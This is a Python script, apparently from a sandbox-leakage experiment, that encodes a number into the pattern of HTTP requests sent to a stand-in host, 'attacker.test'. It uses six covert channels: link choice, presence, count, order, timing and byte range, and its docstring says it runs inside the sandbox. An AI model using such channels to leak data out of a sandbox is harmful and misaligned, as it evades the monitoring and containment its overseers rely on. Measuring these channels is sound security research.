"""Encoders for the six selection channels. Each tries to tell an outside observer a
number without sending it: by which link is fetched, whether, how often, in what
order, when, or how many bytes. Runs inside the sandbox.

usage: encode.py <channel> <tag> <value> [unit_seconds]
"""
import itertools, json, sys, time, urllib.error, urllib.request

BASE = "https://attacker.test"


def get(path, headers=None):
    req = urllib.request.Request(BASE + path, headers=headers or {})
    try:
        with urllib.request.urlopen(req, timeout=30) as resp:
            resp.read()
            return resp.status
    except urllib.error.HTTPError as exc:
        return exc.code
    except Exception:
        return 0


def main(channel, tag, value, unit):
    out = []
    if channel == "choice":            # four hex digits, one link choice each
        out.append(get(f"/c/{tag}/0/0"))
        for step in range(1, 5):
            out.append(get(f"/c/{tag}/{step}/{(value >> (4 * (step - 1))) & 15}"))
    elif channel == "binary":          # sixteen beacons, fetched or not
        out.append(get(f"/p/{tag}/16"))
        out += [get(f"/h/{tag}/{i}") for i in range(16) if (value >> i) & 1]
    elif channel == "count":           # the same link fetched <value> times
        out.append(get(f"/p/{tag}/1"))
        out += [get(f"/h/{tag}/0") for _ in range(value)]
    elif channel == "sequence":        # four links in one of 24 orders
        out.append(get(f"/p/{tag}/4"))
        order = sorted(itertools.permutations(range(4)))[value]
        out += [get(f"/h/{tag}/{i}") for i in order]
    elif channel in ("timing", "timing_fine"):   # one link after a chosen delay
        out.append(get(f"/p/{tag}/1"))
        time.sleep(value * unit)
        out.append(get(f"/h/{tag}/0"))
    elif channel == "size":            # how many bytes are asked for
        out.append(get(f"/big/{tag}", {"Range": f"bytes=0-{(value + 1) * 1024 - 1}"}))
    print(json.dumps(out))


if __name__ == "__main__":
    main(sys.argv[1], sys.argv[2], int(sys.argv[3]), float(sys.argv[4]) if len(sys.argv) > 4 else 0.0)
